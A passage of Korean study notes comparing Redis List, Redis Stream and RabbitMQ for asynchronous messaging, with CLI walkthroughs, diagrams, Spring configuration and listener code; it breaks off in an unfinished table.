// 터미널2에 아래 명령을 수행하면
127.0.0.1:6379> LPUSH queue:notification "orderId:45"
(integer) 1
127.0.0.1:6379> LPUSH queue:notification "orderId:46"
(integer) 1
```

- `orderId:45`는 기다린 터미널1만 받고, `orderId:46`은 터미널 3만 받는다.

**꺼낸 뒤 서버가 죽으면? → BLMOVE로 ‘처리 중’ 리스트에 옮겨두기**

`RPOP`과 `BRPOP`은 꺼내는 순간 메시지가 리스트에서 사라진다.

알림을 보내기 전에 서버가 죽으면 그 메시지는 Redis에도, 서버에도 없다.

그래서, 꺼낼 때 바로 비우지 않고 **처리 중 리스트**로 옮겨둔다. 처리가 끝나면 그때 지운다.

```mermaid
flowchart LR
    Q[(queue:notification)] -- "① BLMOVE (꺼내면서 옮기기)" --> PR[(queue:notification:processing)]
    PR -- "② 처리 완료 → LREM (삭제)" --> D((끝))
    PR -. "③ 처리 중 죽으면 남아 있음 → 다시 큐로" .-> Q
```

1. `BLMOVE`로 메시지를 꺼내면서 동시에 처리 중 리스트에 넣는다.

   꺼내기와 넣기가 원자적으로 일어나서, 그 사이에 죽어도 메시지가 사라지지 않는다.

2. 처리가 끝나면 `LREM`으로 처리 중 리스트에서 지운다.

   이게 처리 완료를 알리는 `ack` 역할이다.

3. 처리 중에 죽으면 메시지가 처리 중 리스트에 남아 있어서, 나중에 다시 큐로 돌려놓을 수 있다.

### 한계

1. 알림 서버가 메시지를 꺼내고 처리하다 죽었다면?

   → `BRPOP`이면 메시지가 사라진다. `BLMOVE`로 막을 수 있지만 복구 로직은 직접 만들어야 한다.

2. 알림 발송이 계속 실패한다면?

   → 재시도 횟수 관리, DLQ를 직접 만들어야 한다.

3. 포인트 서버도 주문 완료를 알아야 한다면?

   → 한 메시지는 한 명만 가져가서, 서비스마다 큐를 따로 만들어야 한다.

4. 지난 메시지를 다시 처리하고 싶다면?

   → 꺼내면 사라져서 다시 읽을 수 없다.

5. 소비가 생산을 못 따라간다면?

   → 메시지가 Redis 메모리에 계속 쌓인다.


### 정리

**사용 상황 →** 여러 서버가 작업을 나눠 처리하고, 가끔 실패해도 다시 시도할 수 있는 간단한 작업 큐에 쓴다.

ex) 회원가입 환경 메일 발송 (한 명만 처리하면 되고, 유실되어도 치명적이지 않다.)

ex) 업로드 이미지 썸네일 생성 (워커 여러 대가 나눠 처리)

결제 완료 후 포인트 적립은 `BLMOVE` 패턴과 복구 로직까지 직접 만들어야 하기에 부적합

주문 완료 이벤트를 여러 서비스가 구독하는 상황에서도 한 메시지를 한 명만 가져가기 때문에 부적합.

**→ Redis List는 우체통이다.**

- 넣어두면 남아있다. → 받는 사람이 없어도 꺼내갈 때까지 기다린다.
- 꺼내간 한 명만 가져간다. → 서버를 늘리면 일을 나눠서 처리한다.
- 꺼내면 우체통에서 사라진다. → 가져가다 일어버리면 끝이고, 다시 볼 수도 없다.

## 5. Redis Stream

Redis Stream은 메시지를 시간 순서대로 계속 덧붙이는 로그 형태의 자료구조이다.

메시지를 저장하고, 여러 컨슈머 그룹이 각자 읽고, 처리 완료(ack)를 추적하는 기능까지 들어있다.

| List의 한계 | Stream에서는? |
| --- | --- |
| 꺼내는 순간 사라져서, 처리 중 서버가 죽으면 메시지도 사라진다. | 읽어도 지워지지 않는다. ack전까지 기록이 남고, 다른 서버가 이어받을 수 있다. |
| ack, 재시도, 장애 복구를 `BLMOVE` 패턴으로 직접 만들어야 한다. | PEL, 전달 횟수 기능으로 들어있다. |
| 한 메시지를 한 명만 가져가서, 서비스마다 큐를 따로 만들어야 한다. | 컨슈머 그룹: 그룹끼리는 모두 받고, 그룹 안에서는 나눠 받는다. |
| 꺼내면 사라져서 지난 메시지를 다시 처리할 수 없다. | 로그로 남아서 다시 읽을 수 있다. |

> 즉, Pub/Sub처럼 여러 곳이 같은 메시지를 받으면서, List처럼 일을 나눠 처리하는 것을 한 번에 할 수 있다.
>

**구조**

```mermaid
flowchart LR
    P[주문 서버<br/>Producer] -- XADD --> S[(stream:order)]
    S --> G1{{그룹 notification}}
    S --> G2{{그룹 point}}
    G1 -- 메시지 1 --> C1[알림 서버 1]
    G1 -- 메시지 2 --> C2[알림 서버 2]
    G2 -- "메시지 1, 2" --> C3[포인트 서버]
```

Stream 안에는 메시지가 ID 순서대로 쌓인다.

```mermaid
ID                 필드
1795600000000-0    orderId=42    ← 가장 오래된 메시지
1795600000001-0    orderId=43
1795600000002-0    orderId=44    ← XADD는 항상 맨 뒤에 덧붙인다
```

- **Entry(메시지):** ID와 필드 값 쌍으로 이뤄진다.

  ID는 <타임스탬프-순번> 형태이고, `XADD`할 때 *를 주면 Redis가 알아서 만들어준다.

  ID는 항상 커지기만 해서 “어디까지 읽었는지”를 ID 하나로 표시할 수 있다.

- **Consumer Group**: 같은 Stream을 읽는 독립적인 그룹.

  그룹마다 “어디까지 나눠줬는지”를 따로 기억한다.

- **Consumer**: 그룹 안의 개별 서버

  그룹 안에서는 메시지 하나를 한 컨슈머만 받는다.

- **PEL(Pending Entries List):** 컨슈머에게 줬지만 아직 ack를 받지 못한 메시지 목록

  누가 받았는지, 받은 지 얼마나 지나는지, 몇 번 전달됐는지를 기록한다.


**핵심 특징**

1. 메시지를 저장한다. → 받는 쪽이 없어도 남아있고, ack를 해도 지워지지 않는다.
2. 그룹끼리는 모두 받는다. → 알림 그룹과 포인트 그룹이 같은 메시지를 각자 받는다.
3. 그룹 안에서는 나눠 받는다. → 알림 서버를 3대로 늘리면 일을 나눠 처리한다.
4. ack 전까지 PEL에 남는다 → 처리하다 죽어도 다른 컨슈머가 이어받을 수 있다.
5. 지난 메시지를 다시 읽을 수 있다. → 새 그룹을 만들면 처음부터 읽을 수도 있다.

**기본 명령어**

| 명령어 | 설명 |
| --- | --- |
| `XADD stream:order * orderId 42` | 메시지 추가. `*`는 ID 자동 생성. 반환값은 생성된 ID |
| `XLEN stream:order` | 메시지 개수 |
| `XRANGE stream:order - +` | 처음부터 끝까지 조회 (보기만) |
| `XGROUP CREAT stream:order notification 0 MKSTREAM` | 그룹 생성. 0은 처음부터, $는 지금 이후 메시지부터.
`MKSTREAM`은 Stream이 없으면 같이 만든다. |
| `XREADGROUP GROUP notification worker-1 COUNT 10 BLOCK 5000 STREAMS stream:order >` | 그룹으로 읽기. 없으면 최대 5초 기다린다. |
| `XACK stream:order notification <ID>` | 처리 완료 표시. PEL에서 지운다. |
| `XPENDING stream:order notification` | ack 안 된 메시지 현황 |

**Stream은 내부적으로 어떻게 동작할까?**

Pub/Sub은 채널별 구독자 Set,

List는 메시지와 기다리는 클라이언트 줄만 들고 있었다.

누가 무엇을 받아 갔는지는 아무도 기억하지 않는다.

Stream은 **무엇을 보냈는지(메시지 로그)와 누가 무엇을 받았는지(그룹별 상태)**를 함께 들고 있다.

```mermaid
stream:order
├─ 메시지 로그: [42] [43] [44] ...      ← ID 순서대로 저장
├─ 그룹 notification
│   ├─ last-delivered-id: 43            ← 여기까지 나눠줬다
│   └─ PEL: { 43 → worker-2, 전달 1회 }  ← 줬지만 아직 ack 안 됨
└─ 그룹 point
    ├─ last-delivered-id: 44
    └─ PEL: { }
```

- `XREADGROUP ... >`: last-delivered-id 다음 메시지를 컨슈머에게 주고, last-delivered-id를 앞으로 옮기고, PEL에 기록한다.
- `XACK`: PEL에서 지운다. 메시지 로그에서는 지워지지 않는다.
- `XAUTOCLAIM`: PEL에 너무 오래 머문 메시지의 주인을 다른 컨슈머로 바꾸고, 전달 횟수를 1 올린다.

그룹마다 `last-delivered-id`와 `PEL`을 따로 가지기 때문에, 두 그룹이 서로 영향을 주지 않고 같은 Stream을 읽을 수 있다.

### 실습

**메시지가 저장된다.**

```java
127.0.0.1:6379> XADD stream:order * orderId 42
"1795600000000-0"
127.0.0.1:6379> XADD stream:order * orderId 43
"1795600000001-0"
127.0.0.1:6379> XRANGE stream:order - +
1) 1) "1795600000000-0"
   2) 1) "orderId"
      2) "42"
2) 1) "1795600000001-0"
   2) 1) "orderId"
      2) "43"
```

**그룹끼리는 모두 받고, 그룹 안에서는 나눠 받는다.**

```java
// 알림 그룹과 포인트 그룹을 만든다. 0으로 만들었으니 이미 들어있는 메시지부터 읽는다.
127.0.0.1:6379> XGROUP CREATE stream:order notification 0
OK
127.0.0.1:6379> XGROUP CREATE stream:order point 0
OK
```

알림 그룹의 worker-1과 worker-2가 하나씩 읽는다.

```java
// worker-1은 42를, worker-2는 43을 받았다. 같은 그룹 안에서는 나눠 받는다.
127.0.0.1:6379> XREADGROUP GROUP notification worker-1 COUNT 1 STREAMS stream:order >
1) 1) "stream:order"
   2) 1) 1) "1795600000000-0"
         2) 1) "orderId"
            2) "42"
127.0.0.1:6379> XREADGROUP GROUP notification worker-2 COUNT 1 STREAMS stream:order >
1) 1) "stream:order"
   2) 1) 1) "1795600000001-0"
         2) 1) "orderId"
            2) "43"
```

```java
// 포인트 그룹이 읽는다. 포인트 그룹은 알림 그룹과 상관없이 42와 43을 모두 받는다.
127.0.0.1:6379> XREADGROUP GROUP point worker-1 COUNT 10 STREAMS stream:order >
1) 1) "stream:order"
   2) 1) 1) "1795600000000-0"
         2) 1) "orderId"
            2) "42"
      2) 1) "1795600000001-0"
         2) 1) "orderId"
            2) "43"
```

**ack 전까지 PEL에 남는다.**

```java
127.0.0.1:6379> XPENDING stream:order notification
1) (integer) 2
2) "1795600000000-0"
3) "1795600000001-0"
4) 1) 1) "worker-1"
      2) "1"
   2) 1) "worker-2"
      2) "1"
```

알림 그룹에 ack 안 된 메시지가 2개 있고, worker-1과 worker-2가 하나씩 들고 있다.

worker-1이 처리를 끝내고 ack한다.

```java
127.0.0.1:6379> XACK stream:order notification 1795600000000-0
(integer) 1
127.0.0.1:6379> XPENDING stream:order notification
1) (integer) 1
2) "1795600000001-0"
3) "1795600000001-0"
4) 1) 1) "worker-2"
      2) "1"
```

**죽은 서버의 메시지를 다른 서버가 이어받는다.**

```java
// worker-2가 43을 받은 뒤 죽었다고 하자. 
// ack가 영영 오지 않는다.
// 10초 이상 지난 뒤 worker-1이 가져간다.
127.0.0.1:6379> XAUTOCLAIM stream:order notification worker-1 10000 0-0
1) "0-0" // PEL을 끝까지 다 훑었다는 뜻이다.
2) 1) 1) "1795600000001-0"
      2) 1) "orderId"
         2) "43"
3) (empty array) // PEL에는 있는데 Stream에서는 이미 지워진 메시지 ID 목록이다.
```

- `10000`: 10초 넘게 ack되지 않은 메시지만 가져온다.

```java
// 주인이 바뀌었는지 확인한다.
127.0.0.1:6379> XPENDING stream:order notification - + 10
1) 1) "1795600000001-0"
   2) "worker-1"
   3) (integer) 2731
   4) (integer) 2
```

- 주인이 worker-1로 바뀌었고, `2731`(받은 지 지난 시간)은 다시 0부터 센다.
- `2는 전달 횟수`. 이 숫자가 계속 커지는 메시지는 “계속 실패하는 메시지”라는 뜻이라, 일정 횟수를 넘으면 DLQ에 담는다. 처리가 끝났으면 ack한다.

```java
127.0.0.1:6379> XACK stream:order notification 1795600000001-0
(integer) 1
```

**지난 메시지를 다시 읽을 수 있다.**

```java
// 모두 ack했는데도 메시지는 남아 있다.
// List는 꺼내는 순간 사라졌지만, Stream에서는 ack는 PEL에서 지우는 것이지
// 메시지를 지우는 게 아니다.
127.0.0.1:6379> XLEN stream:order
(integer) 2
```

- 나중에 쿠폰 서버가 새로 붙었다면, 그룹을 `0`부터 만들어서 지난 메시지를 처음부터 처리할 수 있다.

```java
127.0.0.1:6379> XGROUP CREATE stream:order coupon 0
OK
127.0.0.1:6379> XREADGROUP GROUP coupon worker-1 COUNT 10 STREAMS stream:order >
1) 1) "stream:order"
   2) 1) 1) "1795600000000-0"
         2) 1) "orderId"
            2) "42"
      2) 1) "1795600000001-0"
         2) 1) "orderId"
            2) "43"
```

### 한계

1. 알림은 보냈는데 ack 직전에 서버가 죽었다면?

   → 다른 서버가 이어받아 한 번 더 보낸다. 중복 처리를 막는 건 직접해야 한다.

2. ack를 해도 메시지가 지워지지 않는다면?

   → 직접 정리하지 않으면 메모리가 계속 늘어난다.

3. 이어받기, 재시도, DLQ

   → PEL과 전달 횟수는 Redis가 기록해주지만, 이어받고 DLQ로 옮기는 코드는 직접 작성해야 한다.

4. Redis 서버가 죽었다면?

   → 메모리에 있다가 디스크에 주기적으로 저장된다.

5. 메시지가 아주 많다면?

   → Stream 하나는 Redis 노드 하나에 저장된다. Kafka처럼 여러 서버에 나눠 담을 수 없다.


### 정리

**사용 상황 → 이미 Redis를 쓰고 있고, 메시지가 유실되면 안되지만, 별도 메시지 브로커까지 운영하기는 부담스러울 때 쓴다.**

ex) 주문 완료 후 알림 발송 → 유실 없이 처리, 서버를 늘려도 나눠서 한 번씩 처리

ex) 주문 완료 이벤트를 알림, 포인트, 쿠폰 서버가 각자 처리

결제 완료 후 포인트 적립 → 유실은 막지만 중복 처리될 수 있다. 멱등하게 만들면 ㄱㅊ

대용량 이벤트를 며칠, 몇 주씩 보관하고 다시 처리 → 메모리 기반이라 많이, 오래 담기 어렵다 → Kafka

메시지 내용에 따라 여러 큐로 복잡하게 나눠 보내기 → 라우팅 기능이 없다 → RabbitMQ

**→ Redis Stream은 “팀별로 체크하는 업무 게시판”이다.**

- 글은 게시판에 남는다. → 받는 쪽이 없어도 저장되고, 지난 글도 다시 볼 수 있다.
- 팀마다 각자 읽는다. → 그룹끼리는 같은 메시지를 모두 받는다.
- 팀 안에서는 한 명이 맡는다. → 그룹 안에서는 나눠서 처리한다.
- 끝나면 완료 체크, 담당자가 사라지면 다른 사람이 가져간다. ACK, PEL
- 게시판 정리는 직접 해야 한다.

## Redis 비동기 3가지 비교하기

|  | Pub/Sub | List | Stream |
| --- | --- | --- | --- |
| 비유 | 방송 (BroadCast) | 우체통 | 팀별 업무 게시판 |
| 저장 | X | 꺼낼 때까지 | (정리는 직접) |
| 받는 대상 | 구독자 모두 | 꺼낸 한 명 | 그룹끼리는 모두, 그룹 안에서는 한 명 |
| 받는 쪽이 없을 때 | 사라진다 | 쌓여서 기다린다 | 남아서 기다린다 |
| 처리 중 실패 | 사라진다 | 사라진다 (`BLMOVE`로 직접 보완) | PEL에 남아 다른 컨슈머가 이어받는다. |
| 전달 보장 | at-most-once | at-most-once 
(직접 보완하면 at-least-once) | at-least-once (전달 보장) |
| 지난 메시지 다시 읽기 | X | X | O |
| 전달 방식 | Redis가 밀어준다 (push) | 컨슈머가 꺼내간다 (pull) | pull |
| 스프링 | `@RedisListener` | 반복문 | `StreamMessageListenerContainer` |

| 이런 상황이라면 | 쓸 것 | 예시 |
| --- | --- | --- |
| 모든 서버가 실시간으로 받아야 하고, 놓쳐도 괜찮다 | Pub/Sub | 채팅 메시지 전파, 로컬 캐시 무효화, Redisson 분산락 해제 알림 |
| 여러 서버가 일을 나눠 처리하면 되고,
가끔 실패해도 다시 시도할 수 있다. | List | 회원가입 환영 메일, 이미지 썸네일 생성 |
| 유실되면 안되고, 
처리 중 실패도 복구해야 한다. | Stream | 주문 완료 후 알림 발송 |
| 같은 이벤트를 여러 서비스가 각자 처리해야 한다 | Stream (서비스마다 그룹) | 주문 완료 → 알림, 포인트, 쿠폰 |
| 메시지 내용에 따라 여러 큐로 복잡하게 나눠 보내야 한다. | RabbitMQ | 작업 종류별 라우팅 |
| 대용량 이벤트를 오래 보관하고 다시 처리해야 한다. | Kafka | 이벤트 로그, 데이터 파이프라인 |

</details>

<details>
<summary>RabbitMQ</summary>

RabbitMQ는 1. 메시지를 받아 저장하고, 2. 규칙에 따라 알맞은 큐로 나눠 보내고(`라우팅`), 3. 받는 쪽이 처리를 끝냈는지(`ack`)까지 관리하는 메시지 브로커이다.

| Redis Stream 한계 | RabbitMQ에서는? |
| --- | --- |
| 죽은 서버의 메시지 이어받기, 재시도, DLQ를 직접 구현해야 한다. | 컨슈머가 죽으면 브로커가 메시지를 다시 큐에 넣는다. DLQ는 간편하게 사용 가능하다. |
| 라우팅 기능이 없다. | Exchange가 메시지의 주소(`routing key`)를 보고 큐를 골라준다. |
| 메모리 기반이라 Redis가 죽으면 최근 메시지가 사라질 수 있다. | 디스크에 저장하고, `quorum queue`로 여러 서버에 복제할 수 있다. |
| 스프링에서 컨테이너와 그룹 생성을 직접 등록해야 한다. | `@RabbitListener` 한 줄. Exchange, 큐, 연결 규칙도 자동으로 만들어진다. |

**→ 즉, Redis Stream에서 직접 만들었던 안전장치를 브로커가 기본 기능으로 제공하고, 라우팅 기능이 더해진 것이다.**

## **구조**

```mermaid
flowchart LR
    P[주문 서버<br/>Producer] -- "routing key:<br/>order.completed" --> X{{order.exchange<br/>topic}}
    X -- "order.*" --> Q1[(notification.queue)]
    X -- "order.completed" --> Q2[(point.queue)]
    Q1 --> C1[알림 서버 1]
    Q1 --> C2[알림 서버 2]
    Q2 --> C3[포인트 서버]
```

메시지는 **Producer → Exchange → (Binding) → Queue → Consumer** 순서로 흐른다.

- **Producer**: 메시지를 보내는 쪽. 큐가 아니라 `Exchange`에 보낸다. 이때 메시지에 `routing key`를 붙인다.
- **Routing Key**: 메시지에 붙는 주소. `order.completed`처럼 점으로 단어를 구분해서 쓰는 경우가 많다.
- **Exchange**: 메시지를 받아서 어느 큐로 보낼 지 정하는 곳. 메시지를 저장하지 않고, 규칙대로 나눠 보내기만 한다.
- **Binding**: Exchange와 큐를 잇는 규칙.

  `order.*` 주소를 가진 메시지는 `notification.queue`로 처럼 정한다.

  이때 Binding에 적는 `order.*`를 binding key라고 한다.

- **Queue**: 메시지가 저장되는 곳. 컨슈머가 가져갈 때까지 기다린다.
- **Consumer**: 큐를 구독하고 있다가 메시지를 받아 처리하는 쪽

**특징**

1. Producer는 Exchange에만 보낸다. 어느 큐로 갈지는 브로커가 Binding 규칙을 보고 정한다.
2. 메시지는 큐에 저장된다. 받는 쪽이 없어도 쌓여서 기다린다.
3. 서비스마다 큐를 하나씩 두면, 같은 메시지를 서비스마다 각자 받는다.
4. 큐 하나에 컨슈머를 여러 개 붙이면 나눠 받는다. 알림 서버를 3대로 늘리면 일을 나눠 처리한다.
5. 컨슈머가 ack를 보내야 큐에서 지워진다. ack 전에 컨슈머가 죽으면 브로커가 다시 큐에 넣는다.
6. 브로커가 컨슈머에게 밀어준다(push). Stream처럼 컨슈머가 반복해서 가져가는 pull 방식이 아니다.

## Exchange 종류

Exchange는 `어떤 규칙으로 큐를 고를지`에 따라 4가지가 있다.

### 1. Direct

routing key가 binding key와 `정확히 같은` 큐로 메세지 전달

!image.png

`rabbit` → rabbit 큐

`dog` → 해당 큐가 없어서 버려짐

ex) `email` → 이메일 큐, `sms` → sms 큐

### 2. Topic

routing key를 패턴으로 비교해서 맞는 큐로 메시지 전달

!image.png

`animal.rabbit`은 `animal.turtle` 패턴과 일치하지 않아 전달되지 않는다.

!image.png

`animal.rabbit`, `animal.*`, `#`(0개 이상 단어)는 모두 `anmial.rabbit`과 일치해 전달된다.

ex) `order.*` → 알림 큐, `order.completed` → 포인트 큐

### 3. Headers

routing key 대신 메시지 헤더 값으로 메시지 전달

!image.png

`Queue 1` → `all`: rabbit/turtle 모두 일치해 전달

`Queue 2` → `all`: rabbit은 일치하지만 turtle이 일치하지 않아 전달 x

`Queue 3` → `any`: rabbit이 일치해 전달

| key | value | 설정 |
| --- | --- | --- |
| x-match | `all` | Binding에 적은 조건이 모두 메시지 헤더에 있으면 전달 |
| x-match | `any` | Binding에 적은 조건 중 하나라도 메시지 헤더에 있으면 전달 |

ex) 헤더가 `region-kr`인 메시지만

### 4. Fanout

routing key를 무시하고 연결된 모든 큐로 메시지 전달

!image.png

fanout은 저장되는 Pub/Sub이다.

ex) 주문 완료 → 알림, 포인트, 쿠폰 큐 모두

## Topic

가장 많이 사용하는 것은 `topic`이다.

- `*`: 단어 정확히 1개
- `#`: 단어 0개 이상

```mermaid
flowchart LR
    X{{order.exchange<br/>topic}}
    X -- "order.*" --> Q1[(notification.queue)]
    X -- "order.completed" --> Q2[(point.queue)]
```

| routing key | 도착하는 큐 |
| --- | --- |
| `order.completed` | notification.queue, point.queue |
| `order.canceled` | notification.queue |
| `payment.completed` | 없음 → 버려진다. |

## 메시지를 지키는 장치

메시지가 Producer에서 Consumer까지 가는 동안 사라질 수 있는 지점은 총 5군데이다.

RabbitMQ는 지점마다 막는 장치가 있다.

```mermaid
flowchart LR
    P[Producer] -->|"① 보내기"| X{{Exchange}}
    X -->|"② 라우팅"| Q[("Queue<br/>③ 저장")]
    Q -->|"④ 받기"| C[Consumer]
    Q -.->|"⑤ 계속 실패"| D[(DLQ)]
```

| 지점 | 무엇이 잘못될 수 있나 | 막는 장치 |
| --- | --- | --- |
|   1. 보내기 | 네트워크 문제로 브로커에 도착하지 못했는데, Producer는 모른다. | Publisher Confirm |
| 2. 라우팅 | 맞는 큐가 없어서 조용히 버려진다. | mandatory, Alternate Exchange |
| 3. 저장 | 브로커가 재시작되거나 서버가 죽는다. | durable 큐, persistent 메시지, quorum queue |
| 4. 받기 | 처리하다 컨슈머가 죽는다. | ack, 자동 재전달 |
| 5. 계속 실패 | 같은 메시지가 계속 실패해서 무한 반복된다. | 재시도 횟수 제한 + DLX |

### 1. Producer → Exchange 사이 에러

`convertAndSend()`는 메시지를 네트워크로 내보내고 끝난다. → 브로커가 정말 받았는지는 모른다.

`Publisher Confirm`을 켜면 브로커가 메시지마다 “받았다(ack)” 또는 “못 받았다(nack)”를 회신한다.

- 메시지가 durable 큐로 가는 경우 → 디스크에 쓴 뒤에 ack가 온다.
- quorum queue로 가는 경우 → 과반수의 복제본이 받은 뒤에 ack가 온다.
- nack가 오거나 회신이 안오면, Producer가 다시 보내거나 실패를 기록한다.

### 2. Exchange → Queue 사이 에러

맞는 큐가 없는 메시지는 조용히 버려진다.

게다가 Publisher Confirm을 켜도 ack가 온다.

브로커 입장에서는 “받아서 규칙대로 처리했다(보낼 큐가 없었을 뿐)”이기 때문에.

막는 방법은 두 가지이다.

1. mandatory 플래그: 라우팅에 실패하면 메시지를 Producer에게 돌려준다.
2. Alternate Exchange: 라우팅에 실패한 메시지를 미리 정해둔 다른 Exchange로 보낸다.

**mandatory 설정하기**

```yaml
spring:
  rabbitmq:
    publisher-returns: true   # 돌려받은 메시지를 받을 수 있게 한다
    template:
      mandatory: true         # 보낼 때 mandatory 플래그를 붙인다
```

켜기만 하면 안되고, 돌아온 메시지를 받아서 처리할 `ReturnsCallback`도 등록해야 한다.

```yaml
template.setReturnsCallback(returned ->
        log.error("라우팅 실패: routingKey={}, reply={}",
                returned.getRoutingKey(), returned.getReplyText()));
```

### 3. Queue 저장 사이 에러

브로커가 재시작되어도 메시지가 남으려면 두 가지 모두 필요하다.

1. durable큐: 큐 자체가 재시작 후에도 남는다.
2. persistent 메시지: 브로커가 재시작되어도 메시지를 남긴다.

스프링은 위 둘 다 켜져있다.

`Queue`, `Exchange`는 durable이고, `RabbitTemplate`으로 보내는 메시지는 persistent다.

**quorum queue**

RabbitMQ 서버 한 대가 통째로 죽는 상황까지 대비하려면 큐를 여러 서버에 복제해야 한다.

이때 쓰는 게 quorum queue다.

### 4. Queue → Consumer 사이 에러

컨슈머가 죽으면 브로커가 알아서 되돌린다.

!image.png

ack 전에 컨슈머의 연결이 끊기면, 브로커가 그 컨슈머가 들고 있던 메시지를 자동으로 다시 큐에 넣는다.

다시 전달되는 메시지에는 `redelivered = true` 표시가 붙는다.

### 5. 계속 실패하면 → DLX (Dead Letter Exchange)

알림 서버가 어떤 메시지만 계속 처리하지 못한다면, 따로 빼두는 곳이 DLX이다.

```mermaid
flowchart LR
    X{{order.exchange}} -- "order.*" --> Q[(notification.queue)]
    Q -- "reject<br/>(다시 넣지 않음)" --> DLX{{order.dlx}}
    DLX -- "notification" --> DLQ[(notification.dlq)]
```

DLQ로 간 메시지에는 `x-death` 헤더가 붙어서 `왜, 어느 큐에서, 몇 번 죽었는지` 알 수 있다.

원인을 고친 뒤 원래 Exchange로 다시 보낸다.

## 실습

**RabbitMQ 실행하기**

```java
// PowerShell
docker run -d --name rabbitmq -p 5672:5672 -p 15672:15672 rabbitmq:4-management
```

**의존성**

```groovy
// Spring Boot 4.2 이상
implementation 'org.springframework.boot:spring-boot-starter-rabbitmq'

// Spring Boot 4.1 이하 
implementation 'org.springframework.boot:spring-boot-starter-amqp'
```

**application.yaml**

```yaml
spring:
  rabbitmq:
    host: localhost
    port: 5672
    username: guest
    password: guest
    listener:
      simple:
        acknowledge-mode: auto   # 기본값. 정상 종료면 ack, 예외면 돌려보낸다
        prefetch: 250            # 기본값. 한 컨슈머가 ack 없이 받아둘 수 있는 최대 개수
        retry:
          enabled: true          # 기본값은 false
          max-retries: 2         # 첫 시도 + 재시도 2번 = 총 3번 
          initial-interval: 1s   # 첫 재시도까지 1초
          multiplier: 2          # 다음 재시도는 2초
          max-interval: 10s      # 아무리 늘어나도 10초까지
```

**RabbitConfig (Exchange, Queue, Binding, DLX, DLQ 선언)**

```groovy
@Configuration
public class RabbitConfig {

    public static final String EXCHANGE = "order.exchange";
    public static final String NOTIFICATION_QUEUE = "notification.queue";
    public static final String POINT_QUEUE = "point.queue";

    public static final String DLX = "order.dlx";
    public static final String NOTIFICATION_DLQ = "notification.dlq";

    // Exchange
    @Bean
    public TopicExchange orderExchange() {
        return new TopicExchange(EXCHANGE);
    }

    // Queue
    @Bean
    public Queue notificationQueue() {
        return QueueBuilder.durable(NOTIFICATION_QUEUE)
                .quorum()                              // x-queue-type: quorum
                .deadLetterExchange(DLX)               // x-dead-letter-exchange
                .deadLetterRoutingKey("notification")  // x-dead-letter-routing-key
                .build();
    }

    @Bean
    public Queue pointQueue() {
        return QueueBuilder.durable(POINT_QUEUE)
				        .quorum()
				        .build();
    }

    // Binding
    @Bean
    public Binding notificationBinding() {
        return BindingBuilder.bind(notificationQueue())
				        .to(orderExchange())
				        .with("order.*");
    }

    @Bean
    public Binding pointBinding() {
        return BindingBuilder.bind(pointQueue())
				        .to(orderExchange())
				        .with("order.completed");
    }

    // DLX, DLQ
    @Bean
    public DirectExchange deadLetterExchange() {
        return new DirectExchange(DLX);
    }

    @Bean
    public Queue notificationDlq() {
        return QueueBuilder.durable(NOTIFICATION_DLQ)
						     .quorum()
						     .build();
    }

    @Bean
    public Binding notificationDlqBinding() {
        return BindingBuilder.bind(notificationDlq())
				        .to(deadLetterExchange())
				        .with("notification");
    }

    // 객체 ↔ JSON 변환
    @Bean
    public MessageConverter messageConverter() {
        return new JacksonJsonMessageConverter();
    }
}
```

- `durable`: 브로커가 재시작되어도 큐가 남아 있게 한다.
- `quorum`: 큐를 여러 노드에 복제하는 큐 타입을 고른다.
- `deadLetterRoutingKey`: 실패한 메시지를 DLX로 보낼 때 어떤 라우킹 키를 붙일지 정한다.

만약 routing key가 “`welcome.*`”라면 order exchange까지는 도착한 뒤에 매칭되는 큐가 없어서 버려지는 것이다. (mandatory 설정을 하면 버려지지는 않음)

라우팅 키는 어느 exchange로 갈지를 정하지 않고, 발행할 때 직접 지정하는 것이다. (메시지가 어느 exchange로 갈지는 발행자가 넘긴 exchange 이름이 정한다.)

**주고 받을 메시지**

```groovy
public record OrderEvent(Long orderId, Long memberId) {
}
```

**보내기 (Producer)**

```groovy
@Service
@RequiredArgsConstructor
public class OrderEventProducer {

    private final RabbitTemplate rabbitTemplate;

    public void publish(String routingKey, OrderEvent event) {
        // Exchange 이름 + routing key(주소) + 메시지. 어느 큐로 갈지는 모른다
        rabbitTemplate.convertAndSend(RabbitConfig.EXCHANGE, routingKey, event);
    }
}
```

**받기 (Listener)**

```java
@Slf4j
@Component
public class NotificationListener {

    @RabbitListener(queues = RabbitConfig.NOTIFICATION_QUEUE)
    public void handle(OrderEvent event,
                       @Header(AmqpHeaders.RECEIVED_ROUTING_KEY) String routingKey) {
        log.info("[알림] {} 주문 {}", routingKey, event.orderId());

        if (event.orderId() == 0) {
            throw new IllegalStateException("알림 발송 실패"); // 실패 시연용
        }
        // 알림 발송
    }
    // 정상적으로 끝나면 → 스프링이 ack
    // 예외를 던지면 → 재시도 → 그래도 실패하면 reject → order.dlx → notification.dlq
}
```

```groovy
@Slf4j
@Component
public class PointListener {

    @RabbitListener(queues = RabbitConfig.POINT_QUEUE)
    public void handle(OrderEvent event) {
        log.info("[포인트] 주문 {} 적립", event.orderId());
    }
}
```

- `@Header(AmqpHeaders.RECEIVED_ROUTING_KEY)`: 메시지가 어떤 주소로 왔는지 받는다.

  notification.queue에는 `order.completed`와 `order.canceled`가 모두 오니, 이 값으로 구분할 수 있다.

- ack 코드가 없다. 스프링의 기본 ack 모드(`auto`)가 메서드 결과를 보고 알아서 ack하거나 돌려보낸다.

## 한계

1. ack하면 메시지가 지워진다.

   → 지난 메시지를 다시 처리할 수 없다. 나중에 붙은 서비스는 과거 이벤트를 받을 수 없다.

   → Kafka, Redis Stream은 가능

2. 큐에 메시지가 오래, 많이 쌓인다.

   → 큐는 “잠깐 머물다 가는 곳”. 수백만 건씩 쌓이면 메모리와 디스크 부담이 커지고 느려짐

3. 아무 많은 이벤트를 빠르게 처리해야 한다.

   → 서버 한 대가 처리한다. Kafka처럼 파티션으로 나눠 여러 서버에 분산하기 어렵다.

4. 같은 메시지가 두 번 온다.

   → ack 직전 장애, 컨슈머 타임아웃, Producer의 재전송 등으로 중복이 생긴다.

   → 컨슈머는 멱등하게 만들어야한다.

   메시지마다 고유 ID를 두고, 처리 기록을 DB에 유니크 키로 남겨 두 번째 처리는 걸러낸다.


## 정리

**사용 상황 →** 서비스 사이에 메시지를 확실하게 전달해야 하고, 메시지 종류에 따라 받을 곳을 나눠야 하며, 실패 처리를 브로커에 맡기고 싶을 때 쓴다.

| 상황 | RabbitMQ | 이유 |
| --- | --- | --- |
